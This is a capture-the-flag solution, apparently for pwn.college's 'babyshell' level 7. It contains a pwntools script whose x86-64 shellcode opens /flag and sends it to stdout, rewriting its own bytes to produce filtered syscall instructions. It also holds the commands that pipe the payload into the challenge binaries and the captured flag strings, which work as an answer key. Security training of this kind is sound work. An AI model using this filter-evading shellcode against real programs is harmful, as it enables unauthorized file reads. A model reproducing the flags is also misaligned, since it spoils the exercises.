## Solution

<details>
  <summary>teaching1</summary>

```python
from pwn import *

sys.stdout.buffer.write(b"\x90" * 2048 + asm("""
    movabs  rbx, 0x11111167616c662f
    shl     rbx, 0x18
    shr     rbx, 0x18
    push    rbx
    
    mov     rdx, 0x1111111111111104
    shl     rdx, 0x38
    shr     rdx, 0x30
    xor     rsi, rsi
    mov     rdi, rsp
    mov     rax, 0x1111111111111102
    shl     rax, 0x38
    shr     rax, 0x38
    
    mov     bx,  [0x0000000001337852]
    sub     bx,  0xc47a
    mov     [0x0000000001337852], bx
    mov     ecx, ecx
    
    mov     r10, 0x11111111111103e8
    shl     r10, 0x30
    shr     r10, 0x30
    xor     rdx, rdx
    mov     rsi, rax
    mov     rdi, 0x1111111111111101
    shl     rdi, 0x38
    shr     rdi, 0x38
    mov     rax, 0x1111111111111128
    shl     rax, 0x38
    shr     rax, 0x38
    
    mov     bx,  [0x00000000013378a5]
    sub     bx,  0xc47a
    mov     [0x00000000013378a5], bx
    mov     ecx, ecx
    
    xor     rdi, rdi
    mov     rax, 0x111111111111113c
    shl     rax, 0x38
    shr     rax, 0x38
    
    mov     bx,  [0x00000000013378d1]
    sub     bx,  0xc47a
    mov     [0x00000000013378d1], bx
    mov     ecx, ecx    
""", arch="amd64", os="linux"))
```
```bash
python3 babyshell.py | /babyshell_level7_teaching1
# pwn_college{3ddd2fa0a6b8ce222e54ede81ffb9c9bf34bd42b}
```
</details>

<details>
  <summary>testing1</summary>

```python
python3 babyshell.py | /babyshell_level7_testing1
# pwn_college{b87ad04b96c9613ee6af94fa24daf0e6b4143653}
```
</details>

<details>
  <summary>testing2</summary>

```python
python3 babyshell.py | /babyshell_level6_testing2
# pwn_college{4a7f44b2fa8a0f4eb135263d6ecc84d363a7b0bb}
```
</details>